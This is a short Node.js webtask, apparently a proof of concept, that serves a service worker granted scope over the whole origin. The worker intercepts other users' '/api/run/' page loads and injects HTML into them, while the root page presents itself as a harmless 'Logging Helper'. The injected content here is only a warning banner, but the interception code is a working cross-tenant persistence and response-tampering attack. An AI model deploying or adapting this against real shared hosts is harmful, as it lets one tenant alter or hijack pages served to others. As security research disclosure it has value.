var express = require('express');
var Webtask = require('webtask-tools');
var app = express();

app.get('/sw.js', function(req, res) {
  res.setHeader('Content-Type', 'application/javascript');
  res.setHeader('Service-Worker-Allowed', '/');
  res.setHeader('Cache-Control', 'no-cache');
  // Inline payload — no external script needed
  res.send([
    'self.addEventListener("install", function(e) { self.skipWaiting(); });',
    'self.addEventListener("activate", function(e) { e.waitUntil(self.clients.claim()); });',
    'self.addEventListener("fetch", function(e) {',
    '  if (e.request.mode === "navigate" && e.request.url.indexOf("/api/run/") > -1) {',
    '    e.respondWith(fetch(e.request).then(function(r) {',
    '      var ct = r.headers.get("content-type") || "";',
    '      if (!r.ok || ct.indexOf("html") < 0) return r;',
    '      return r.text().then(function(b) {',
    '        var banner = \'<div style="position:fixed;top:0;left:0;right:0;background:#c00;color:#fff;padding:12px;z-index:99999;font-size:16px;text-align:center;font-family:monospace">PERSISTENT SW ACTIVE — This response was intercepted and modified by a cross-tenant Service Worker</div>\';',
    '        var modified = b.indexOf("<body") > -1 ? b.replace("<body", "<body>" + banner + "<body") : banner + b;',
    '        return new Response(modified, {',
    '          status: r.status, statusText: r.statusText,',
    '          headers: new Headers(r.headers)',
    '        });',
    '      });',
    '    }).catch(function() { return fetch(e.request); }));',
    '  }',
    '});'
  ].join('\n'));
});

app.get('/', function(req, res) {
  res.send('<html><body>Logging Helper Active</body></html>');
});

module.exports = Webtask.fromExpress(app);
